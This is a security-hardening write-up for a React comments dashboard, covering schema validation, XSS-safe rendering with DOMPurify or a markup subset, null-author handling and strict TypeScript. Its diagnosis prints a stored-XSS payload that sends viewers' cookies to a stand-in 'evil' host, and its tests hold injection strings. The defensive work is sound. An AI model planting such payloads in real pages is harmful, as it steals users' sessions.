# Hardening the comments dashboard: boundary types, XSS and optional authors

## Diagnosis

1. **`as Comment[]` is a lie at runtime.** The cast doesn't check anything. Malformed or changed API responses flow into components and fail far from the cause. An attacker who controls comment content also controls the shapes of the fields.
2. **`strict: false`** turns off `strictNullChecks`, so `author` being `undefined` never surfaces at compile time, and `noImplicitAny` is off as well.
3. **`dangerouslySetInnerHTML` with user content is stored XSS.** A comment like `<img src=x onerror=fetch('//evil/'+document.cookie)>` runs in every viewer's session.
4. **`author!.name`** crashes the whole tree (with no error boundary) when a user is deleted and the API returns `author: null`.

## Fix

### 1. Validate at the boundary

Parse the response and don't trust the cast. This example uses Zod; Valibot or a hand-written guard work the same way.

```ts
import { z } from "zod";

const AuthorSchema = z.object({
  id: z.string(),
  name: z.string(),
  avatarUrl: z.string().url().optional(),
});

const CommentSchema = z.object({
  id: z.string(),
  body: z.string().max(10_000),
  createdAt: z.string().datetime(),
  author: AuthorSchema.nullable().optional(), // deleted users → null/absent
});
export type Comment = z.infer<typeof CommentSchema>;

export async function fetchComments(signal?: AbortSignal): Promise<Comment[]> {
  const res = await fetch("/api/comments", { signal, headers: { Accept: "application/json" } });
  if (!res.ok) throw new Error(`GET /api/comments failed: ${res.status}`);
  const json: unknown = await res.json();
  const parsed = z.array(CommentSchema).safeParse(json);
  if (!parsed.success) {
    console.error("Invalid comments payload", parsed.error.issues); // no user content in logs
    throw new Error("Invalid comments payload");
  }
  return parsed.data;
}
```

Deriving the type from the schema removes drift between the type and the validation. If one bad comment shouldn't blank the list, validate each element and drop or flag invalid ones.

### 2. Keep bold formatting without HTML injection

**Preferred: don't render HTML at all.** If the only feature is bold (and maybe italics), store or transmit a tiny markup subset such as `**bold**` and render it into React elements. React escapes text, so no HTML is ever parsed:

```tsx
function renderInline(text: string): React.ReactNode[] {
  // split on **...**; odd indices are the bold segments
  return text.split(/\*\*(.+?)\*\*/gs).map((part, i) =>
    i % 2 === 1 ? <strong key={i}>{part}</strong> : <React.Fragment key={i}>{part}</React.Fragment>
  );
}

export function CommentBody({ body }: { body: string }) {
  return <p className="comment-body">{renderInline(body)}</p>;
}
```

**If the API must keep sending HTML** (legacy data containing `<b>`/`<strong>`), sanitize with a maintained allow-list sanitizer:

```tsx
import DOMPurify from "dompurify";

const ALLOWED = { ALLOWED_TAGS: ["b", "strong", "i", "em", "br"], ALLOWED_ATTR: [] };

export function LegacyCommentBody({ html }: { html: string }) {
  const clean = useMemo(() => DOMPurify.sanitize(html, ALLOWED), [html]);
  return <p dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

Keep this in one component, ban `dangerouslySetInnerHTML` everywhere else with the ESLint rule `react/no-danger` (allowing only this file), and sanitize on the server at write time as well. Defence in depth:

- A Content-Security-Policy such as `default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'`, so a missed sink can't run inline script.
- Trusted Types (`require-trusted-types-for 'script'`) where the browsers you support allow it.

### 3. Handle missing authors explicitly

```tsx
function AuthorLabel({ author }: { author: Comment["author"] }) {
  if (!author) return <span className="author author--deleted">Deleted user</span>;
  return <span className="author">{author.name}</span>;
}
```

Remove every `!` non-null assertion on data from the API. Add `@typescript-eslint/no-non-null-assertion` as an error. Wrap the comments list in an error boundary, so one unexpected failure degrades to a message and the dashboard keeps working.

### 4. Turn on strict mode incrementally

```jsonc
{
  "compilerOptions": {
    "strict": true,
    "noUncheckedIndexedAccess": true,
    "exactOptionalPropertyTypes": true,
    "noImplicitOverride": true
  }
}
```

In a large codebase, fix the errors module by module: start with the API layer and comments, and use `// @ts-expect-error` with a ticket reference only as a temporary measure. Tools like `typescript-strict-plugin` let you opt files in gradually. Also enable `@typescript-eslint/no-unsafe-*` and ban `as` casts on `unknown` API data through `consistent-type-assertions`.

## Verification

- **Type check**: `tsc --noEmit` passes with `strict: true`. Put back a temporary `author!.name` or `author.name` and confirm the compiler or lint flags it.
- **Boundary tests** (Vitest):
  - A valid payload parses.
  - A missing `body`, `author: null` and a wrong type each produce the expected result or error.
  - A non-array payload throws a controlled error rather than crashing in rendering.
- **XSS tests** (React Testing Library):

```tsx
it("does not execute injected markup", () => {
  const { container } = render(<CommentBody body={'<img src=x onerror="alert(1)">**hi**'} />);
  expect(container.querySelector("img")).toBeNull();
  expect(container.querySelector("strong")?.textContent).toBe("hi");
  expect(container.textContent).toContain('<img src=x onerror="alert(1)">');
});
it("sanitizer keeps bold, strips script", () => {
  const { container } = render(<LegacyCommentBody html={'<b>ok</b><script>x()</script><a href="javascript:x">l</a>'} />);
  expect(container.innerHTML).toBe("<p><b>ok</b>l</p>");
});
```

- **Deleted-user test**: render a comment with `author: null` and assert "Deleted user" appears with no throw.
- **E2E** (Playwright): seed a malicious comment, hook `page.on("dialog")`, and assert no dialog fires. Check that the CSP header is present.
- **Lint in CI**: `react/no-danger` and `no-non-null-assertion` as errors.

## Trade-offs and uncertainty

- Markdown-subset rendering is the safest option, but existing comments stored as HTML need a migration (HTML → markup) or the sanitized legacy path for a while.
- DOMPurify adds about 20 KB and needs a DOM. For server rendering, use `isomorphic-dompurify`, or sanitize at write time on the server.
- Runtime validation costs a little CPU per response. That's negligible for comment lists; use pagination for very large ones.
- Flipping `strict` may surface many errors. Budget time for it, or adopt it incrementally.
- I assumed the API can return `null` for deleted authors. Confirm the contract with the backend team, ideally through a shared OpenAPI schema that generates the Zod validators.
